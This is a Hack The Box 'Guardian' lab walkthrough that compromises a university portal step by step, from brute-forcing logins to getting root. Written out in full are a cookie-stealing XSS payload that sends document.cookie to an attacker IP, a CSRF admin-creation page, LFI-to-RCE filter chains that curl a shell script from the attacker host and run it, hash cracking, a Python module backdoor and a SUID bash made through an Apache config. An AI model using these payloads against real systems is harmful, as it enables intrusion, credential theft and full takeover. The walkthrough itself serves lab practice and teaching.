# Guardian Normal Pdf

> Imported from `/mnt/hgfs/CTF/HTB/Guardian_normal_PDF.pdf`
> Category: `web`

## Page 1

https://app.hackthebox.com/machines/Guardian




IP


  10.10.11.84


Domain/Hosts


  guardian.htb portal.guardian.htb gitea.guardian.htb




Nmap Results

## Page 2

guardian.htb 1️⃣
We open http://guardian.htb/ in Browser

We see a Website from a University




We have identified three email addresses and a potential username format

Format: GU<3 DIGIT><YEAR>

## Page 3

We enumerate web directories with Feroxbuster 📂

 feroxbuster -u http://guardian.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-
 directories.txt -x php,html,js,json,txt,log -t 50 -e


Nothing Interesting




We fuzz subdomains with FFUF

## Page 4

ffuf -u http://10.129.123.91 -H "Host: FUZZ.guardian.htb" -w
 /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt --fw 20


We Found the Subdomain portal ✅ (add to our host File)




portal.guardian.htb 2️⃣
We open http://portal.guardian.htb in Browser

We get to a login page where we have to enter a student ID (same format as the email addresses we
found)




We click on Help an can Download a PDF

## Page 5

http://portal.guardian.htb/static/downloads/Guardian_University_Student_Portal_Guide.pdf




Here we see a Default Password GUI1234




      Bruteforce

   Now we know in which format the username has to be GU<3 DIGIT><YEAR> and we have a standard
   password GU1234 let's create a wordlist and start a brute force attack



We create the Wordlist

  for y in {2018..2025}; do for i in {0..999}; do printf "GU%03d%s\n" "$i" "$y"; done; done >
  gu_wordlist.txt

## Page 6

We check the Source Code

view-source:http://portal.guardian.htb/login.php


      Info

   We analyzed the source code of the Guardian University login page. The page uses a simple POST request
   to /login.php with the parameters username and password . No CSRF tokens or additional security
   mechanisms are present, and error messages clearly state "Invalid username or password". This predictable
   response allowed us to automate login attempts using a custom wordlist.




We brute-force login with Hydra

  hydra -L gu_wordlist.txt -p GU1234 portal.guardian.htb http-post-form
  "/login.php:username=^USER^&password=^PASS^:Invalid username or password" -V -t 8 -o hydra_results.txt


1 Valid Login ✅

## Page 7

In hydra_results.txt we found the valid username GU0142023

(PW= GU1234 )




We Login with that Creds and come to

http://portal.guardian.htb/student/home.php




Gitea Creds in Chat

      Chat

   We explored the website and found a student chat feature with two active conversations. When we
   clicked on one of the chats, the browser URL changed to:

   http://portal.guardian.htb/student/chat.php?chat_users[0]=13&chat_users[1]=11 (or =14 ).



   This clearly indicates that the parameters can likely be manipulated to enumerate or access other
   chats.

## Page 8

Info

Burp Suite

We launched a Cluster Bomb attack in Burp Suite targeting both chat_users[0] and
 chat_users[1] parameters. For each parameter, we selected a number payload list from 1 to 20,
allowing us to test all possible chat ID combinations in the range

Parameter1




Parameter2




The response length difference in Burp indicated valid chats, and opening one of them revealed sensitive
data, including Gitea credentials . ✅

## Page 9

Gitea creds

When we open http://portal.guardian.htb/student/chat.php?chat_users[0]=1&chat_users[1]=2

We see the creds for gitea DHsNnk3V503

## Page 10

And in the left Corner the Username
    jamil.enockson




gitea.guardian.htb 3️⃣
We open http://gitea.guardian.htb in Browser

(Before we put in our hostfile)

I try to login with jamil.enockson and DHsNnk3V503 but Fail ❌




Then i add a email Adress and it Works ✅

## Page 11

(the email Format we have see before on http://guardian.htb/ ) jamil.enockson@guardian.htb




We identified the portal.guardian.htb application and examined its source code for clues and
vulnerabilities




      # xss

   We check portal.guardian.htb/composer.json and found that the application uses
   PhpSpreadsheet version 3.7.0, which is known to have a security vulnerability.

   http://gitea.guardian.htb/Guardian/portal.guardian.htb/src/branch/main/composer.json

## Page 12

Reference: GHSA-79xx-vf93-p7cx.




Steal dozent cookie
      Info

   We identified that the portal uses PhpSpreadsheet v3.7.0, which is vulnerable to stored XSS (GHSA-79xx-
   vf93-p7cx).
   We created a malicious .xlsx file with an XSS payload in the sheet name using
   https://www.treegrid.com/FSheet.
   After uploading the file, the payload executed when a lecturer viewed it, exfiltrating their session cookie to
   our controlled server and granting us authenticated access.



Payload for steal Cookie

  <script>fetch('http://YOUR_IP:8080/log?c='+document.cookie)</script>


We visit https://www.treegrid.com/FSheet

Create a new Sheet

## Page 13

Put the Payload there for steal the cookie




Export to cookie_stealer.xlsx

## Page 14

We Upload the cookie_stealer.xlsx there

## Page 15

http://portal.guardian.htb/student/submission.php?assignment_id=15




Start a Python Webserver

  python3 -m http.server 8080


We got the cookie




Lecturer Portal
We open http://portal.guardian.htb/login.php in Browser

Ore use the Existing session with our students user

## Page 16

Put F12 for Devtoools and insert the stoolen cookie and Press F5




After refreshing the page,

➡️we were redirected to the lecturer dashboard.




We go to the Notice Board were can create a new Note

## Page 17

http://portal.guardian.htb/lecturer/notices/create.php

Right Click Inspect

Here we see a valid csrf token

value=" 2e86776f081de87381a3fea0ea73c3f8 "




Create exp.html and insert the csrf token there

(Chat GPT was create the file for me)


  <!DOCTYPE html>
  <html lang="en">
  <head>
      <meta charset="UTF-8">
      <meta name="viewport" content="width=device-width, initial-scale=1.0">
      <title>Admin Creation Exploit</title>
      <style>
            body { font-family: Arial, sans-serif; margin: 20px; }
            form { max-width: 400px; padding: 20px; border: 1px solid #ccc; border-radius: 5px; }
            input, select { width: 100%; margin: 10px 0; padding: 5px; }
            button { background-color: #4CAF50; color: white; padding: 10px 15px; border: none; border-
  radius: 5px; cursor: pointer; }
            button:hover { background-color: #45a049; }
      </style>
  </head>
  <body>
      <h2>Admin Creation Exploit</h2>
      <form method="POST" action="http://portal.guardian.htb/admin/createuser.php" id="exploitForm">
            <input type="hidden" name="csrf_token" value="a8645589d4313aa2161aa430213854d4">
            <input type="hidden" name="username" value="zero">
            <input type="hidden" name="password" value="pa$$w0rd">
            <input type="hidden" name="full_name" value="New Admin">
            <input type="hidden" name="email" value="admin@domain.com">
            <input type="hidden" name="dob" value="1990-01-01">
            <input type="hidden" name="address" value="Admin Address">
            <input type="hidden" name="user_role" value="admin">
            <button type="submit">Create Admin Account</button>
      </form>


      <script>
          // Automatically submit the form
            document.getElementById('exploitForm').submit();
      </script>
  </body>
  </html>


Start a Python Webserver

## Page 18

python3 -m http.server 8080


Create a notice and set a link to our html File




The administrator opened the link and our exp.html was triggered ✅




We login with the user we have put in exp.html

User= zero

PW= pa$$word

## Page 19

Admin Dashboard
Local File Inclusion (LFI) - PHP filter chain exploitation




We go to http://portal.guardian.htb/admin/reports.php

We open a Report for example Enrollement Report

## Page 20

Then it opens

http://portal.guardian.htb/admin/reports.php?report=reports/enrollment.php

look like whe have an LFI Vulerability ⚠️




I try to open /etc/passwd but denied ❌




Create Payload

      Info

## Page 21

We identified that the report parameter in admin/reports.php was vulnerable to Local File Inclusion but
  enforced a file extension check, allowing only files ending with system.php . By appending ,system.php to
  our payload, we bypassed this check while still executing our injected content.

  We leveraged the php://filter wrapper to read and manipulate files, which allowed us to inject a
  malicious PHP payload. To evade WAF rules and encode the payload, we used the
   php_filter_chain_generator.py tool, which generated a long filter chain that reconstructs our PHP code in
  memory.

  This combination of the filter wrapper, the ,system.php suffix bypass, and the generated filter chain
  enabled us to achieve remote code execution.



https://medium.com/@lashin0x/local-file-inclusion-to-remote-code-execution-rce-bea0ec06342a




We clone php_filter_chain_generator repo

 git clone https://github.com/synacktiv/php_filter_chain_generator.git


We generate a PHP filter chain payload

 python3 php_filter_chain_generator.py --chain '<?php system("curl 10.10.xx.xx3/shell.sh -o
 /tmp/shell.sh");?>'

## Page 22

It creates a very Big Payload (for copy just use Right click and copy link )




We generate a PHP payload to chmod shell.sh

  python3 php_filter_chain_generator.py --chain '<?php system("chmod +x /tmp/shell.sh");?>'


We generate a PHP payload to execute shell.sh

  python3 php_filter_chain_generator.py --chain '<?php system("/bin/bash -c /tmp/shell.sh");?>'


Generate the Payload

(Create all 3 Payloads) curl, chmod, execute


  http://portal.guardian.htb/admin/reports.php?report=INSERT_GENERATOR_OUTPUT_HERE,system.php


Start a Webserver

  python3 -m http.server 80


Start a listener

(i like pwncat )


  pwncat-cs -p 4444


We execute all 3 payloads one after the other in the browser




The Server Download the shell.sh and we got a shell back 💪

## Page 23

Lateral Movement
 cat /var/www/portal.guardian.htb/config/config.php


We got the username and PW for the mysql Database and a salt




We access MySQL as root

 mysql -u root -p



 show databases;


 use guardiandb;


 show tables;

## Page 24

SELECT * FROM users;




We insert the first 12 Hashes in guardian_users.hash

And add the Salt after: 8Sb)tM1vs1SS

  694a63de406521120d9b905ee94bae3d863ff9f6637d7b7cb730f7da535fd6d6:8Sb)tM1vs1SS
  c1d8dfaeee103d01a5aec443a98d31294f98c5b4f09a0f02ff4f9a43ee440250:8Sb)tM1vs1SS
  8623e713bb98ba2d46f335d659958ee658eb6370bc4c9ee4ba1cc6f37f97a10e:8Sb)tM1vs1SS
  1d1bb7b3c6a2a461362d2dcb3c3a55e71ed40fb00dd01d92b2a9cd3c0ff284e6:8Sb)tM1vs1SS
  7f6873594c8da097a78322600bc8e42155b2db6cce6f2dab4fa0384e217d0b61:8Sb)tM1vs1SS
  4a072227fe641b6c72af2ac9b16eea24ed3751211fb6807cf4d794ebd1797471:8Sb)tM1vs1SS
  23d701bd2d5fa63e1a0cfe35c65418613f186b4d84330433be6a42ed43fb51e6:8Sb)tM1vs1SS
  c7ea20ae5d78ab74650c7fb7628c4b44b1e7226c31859d503b93379ba7a0d1c2:8Sb)tM1vs1SS
  9b6e003386cd1e24c97661ab4ad2c94cc844789b3916f681ea39c1cbf13c8c75:8Sb)tM1vs1SS
  ba227588efcb86dcf426c5d5c1e2aae58d695d53a1a795b234202ae286da2ef4:8Sb)tM1vs1SS
  18448ce8838aab26600b0a995dfebd79cc355254283702426d1056ca6f5d68b3:8Sb)tM1vs1SS
  b88ac7727aaa9073aa735ee33ba84a3bdd26249fc0e59e7110d5bcdb4da4031a:8Sb)tM1vs1SS




We crack hashes with Hashcat

  hashcat -m 1410 -a 0 guardian_users.hash /usr/share/wordlists/rockyou.txt


Two hashes succesfull cracked

c1d8dfaeee.... = User jamil.enockson ✅
694a63de4.... = Admin User

## Page 25

User Flag 🏁
Login as jamil

(PW= copperhouse56 )


  ssh jamil@guardian.htb


**We got the User Flag

  cat user.txt




Privesc (See below for summary, commands only)
We check sudo privileges

  sudo -l


jamil can run /opt/scripts/utilities/utilities.py as mark




We list details of utilities.py

  ls -l /opt/scripts/utilities/utilities.py



      Info

   The file is owned by root and belongs to the admins group.
   Permissions are rwxr-x--- :

      Owner (root): read, write, execute
      Group (admins): read, execute
      Others: no access

   Since jamil is in the admins group, he can read and execute the script but cannot modify it.

## Page 26

We list details of status.py

 ls -l   /opt/scripts/utilities/utils/status.py


We have write rights to the file because we in the admin Group




We read utilities.py

 cat /opt/scripts/utilities/utilities.py



     Utilities.py

   from utils import db, attachments, logs, status
  → Imports modules from the utils/ directory, including status.py .

  This Python script is a small administration tool that performs different tasks ( backup-db , zip-attachments ,
  collect-logs , system-status ) based on the argument provided.
  Only the mark user can run the first three actions, while system-status is available to all users.

## Page 27

Important

  We couldn’t modify /opt/scripts/utilities/utilities.py directly because it’s owned by root, but the
  script imports modules from /opt/scripts/utilities/utils/ . Since status.py in that directory was
  writable by our user, we replaced it with



We backdoor status.py with a bash shell

 echo 'import os; os.system("/bin/bash")' > /opt/scripts/utilities/utils/status.py


We execute utilities.py as mark

 sudo -u mark /opt/scripts/utilities/utilities.py system-status


We are User mark now

## Page 28

We check sudo rights from mark

  sudo -l


Mark can run /usr/local/bin/safeapache2ctl with root rights




We check safeapache2ctl help ✅

  /usr/local/bin/safeapache2ctl --help


With -f we can add a config File




We create malicious Apache config for rootbash

  mkdir -p /home/mark/confs && printf "ServerName localhost\nLoadModule mpm_event_module
  /usr/lib/apache2/modules/mod_mpm_event.so\nErrorLog \"|/bin/sh -c 'cp /bin/bash /tmp/rootbash && chmod
  +s /tmp/rootbash'\"\nListen 127.0.0.1:8080\n" > /home/mark/confs/root.conf


We start Apache with malicious config

  sudo /usr/local/bin/safeapache2ctl -f /home/mark/confs/root.conf


We spawn root shell with rootbash ✅

  /tmp/rootbash -p




We get the Root Flag 🏁💪

  cat /root/root.txt

## Page 29

Info

Privilege Escalation via Apache Config

We ran sudo -l to check which commands mark could execute, and discovered that he could start
/usr/local/bin/safeapache2ctl as root without a password.
Next, we used safeapache2ctl --help to review its options and found that the -f flag allows us to specify
any Apache configuration file.

With this knowledge, we created a malicious Apache configuration file that uses the ErrorLog directive to
execute a command when Apache starts, creating a SUID Bash binary ( /tmp/rootbash ).
Starting Apache with our custom configuration triggered the command, and we were able to run
 /tmp/rootbash -p to get a root shell.

We knew exactly what to put into the configuration file because Apache documentation and known privilege
escalation techniques show that the ErrorLog directive can pipe logs into shell commands using | .
Directives like ServerName , Listen , and LoadModule were added to ensure Apache would start cleanly.
We intentionally built this minimal configuration to avoid errors while executing our payload ( cp /bin/bash
 /tmp/rootbash && chmod +s /tmp/rootbash ) to escalate privileges to root.




   Privesc

Privesc summarized in short
We backdoor status.py with a bash shell

  echo 'import os; os.system("/bin/bash")' > /opt/scripts/utilities/utils/status.py




We execute utilities.py as mark

  sudo -u mark /opt/scripts/utilities/utilities.py system-status




We create malicious Apache config for rootbash

  mkdir -p /home/mark/confs && printf "ServerName localhost\nLoadModule mpm_event_module
  /usr/lib/apache2/modules/mod_mpm_event.so\nErrorLog \"|/bin/sh -c 'cp /bin/bash /tmp/rootbash &&
  chmod +s /tmp/rootbash'\"\nListen 127.0.0.1:8080\n" > /home/mark/confs/root.conf




We start Apache with malicious config

  sudo /usr/local/bin/safeapache2ctl -f /home/mark/confs/root.conf

## Page 30

We spawn root shell with rootbash ✅

    ls -l /tmp/rootbash && /tmp/rootbash -p




     Info

  📝 Guardian HTB – Summary (English)
     Recon & Enumeration:
            Discovered portal.guardian.htb with login and username format GU<3 DIGITS><YEAR> .
            Found default password in a PDF ( GU1234 ) → Brute-forced user logins.
            Student chat page ( chat.php?chat_users[...] ) allowed parameter manipulation to gather usernames
            and credentials from Gitea.
     Source Code Review:
            composer.json revealed phpoffice/phpspreadsheet 3.7.0 (known XSS vuln).
            Uploaded crafted .xlsx with malicious sheet name → stole lecturer’s cookie.
     Privilege Escalation (Web):
            Logged in as lecturer → used CSRF to create an admin account.
            /admin/reports.php vulnerable to LFI. Used php_filter_chain_generator.py and ,system.php trick
            to bypass validation → RCE achieved.
     Database & Hash Cracking:
            Connected to MySQL database guardiandb .
            Extracted salted SHA256 hashes (global salt 8Sb)tM1vs1SS ) → cracked offline with Hashcat/John.
     Lateral Movement to Mark:
            Discovered sudo -u mark /opt/scripts/utilities/utilities.py .
            Script imports utils/status.py , which was writable → replaced with payload → shell as mark .
     Root Privilege Escalation:
            Abused safeapache2ctl with a malicious Apache config to create a SUID rootbash .
            Executed /tmp/rootbash -p → root shell obtained.

  Exploited Vulnerabilities:

     Weak/default credentials.
     Parameter manipulation in chat feature.
     Outdated PhpSpreadsheet (XSS via sheet name).
     CSRF with weak token validation.
     LFI bypass via ,system.php .
     Weak salted SHA256 password hashing (global salt).
     Writable Python module ( status.py ) for code injection.
     Apache misconfiguration exploited for root escalation



Write up created from
